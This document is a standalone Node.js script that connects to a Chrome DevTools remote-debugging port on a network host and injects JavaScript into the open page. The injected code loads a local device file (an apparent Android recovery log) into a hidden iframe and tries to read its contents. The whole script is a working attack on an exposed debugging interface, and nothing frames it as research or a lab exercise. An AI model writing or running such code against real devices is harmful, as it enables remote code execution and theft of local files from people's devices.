#!/usr/bin/env node
const host='192.168.9.96', port='9222';
const targets=await (await fetch(`http://${host}:${port}/json`)).json();
const page=targets.find(t=>t.type==='page')||targets[0];
const ws=new WebSocket(page.webSocketDebuggerUrl); let id=0; const pending=new Map();
function send(m,p={}){return new Promise((res,rej)=>{const mid=++id;pending.set(mid,{res,rej});ws.send(JSON.stringify({id:mid,method:m,params:p}));});}
ws.addEventListener('message',ev=>{const m=JSON.parse(typeof ev.data==='string'?ev.data:ev.data.toString());if(m.id&&pending.has(m.id)){const p=pending.get(m.id);pending.delete(m.id);m.error?p.rej(new Error(JSON.stringify(m.error))):p.res(m.result);}});
await new Promise((res,rej)=>{ws.addEventListener('open',res);ws.addEventListener('error',rej);setTimeout(()=>rej(new Error('open timeout')),8000);});
const expr=`(async()=>{
  const f=document.createElement('iframe'); f.style.display='none'; f.src='file:///cache/recovery/recovery.log';
  document.body.appendChild(f);
  await new Promise(r=>setTimeout(r,1500));
  let out={};
  try{ out.href=f.contentWindow.location.href; }catch(e){ out.hrefErr=String(e); }
  try{ out.text=f.contentDocument.body.innerText.slice(0,500); }catch(e){ out.textErr=String(e); }
  try{ out.cross=f.contentWindow.document.body.innerText.slice(0,500); }catch(e){ out.crossErr=String(e); }
  return JSON.stringify(out);
})()`;
const r=await send('Runtime.evaluate',{expression:expr,returnByValue:true,awaitPromise:true});
console.log(r.result&&r.result.value, r.exceptionDetails||'');
ws.close(); process.exit(0);
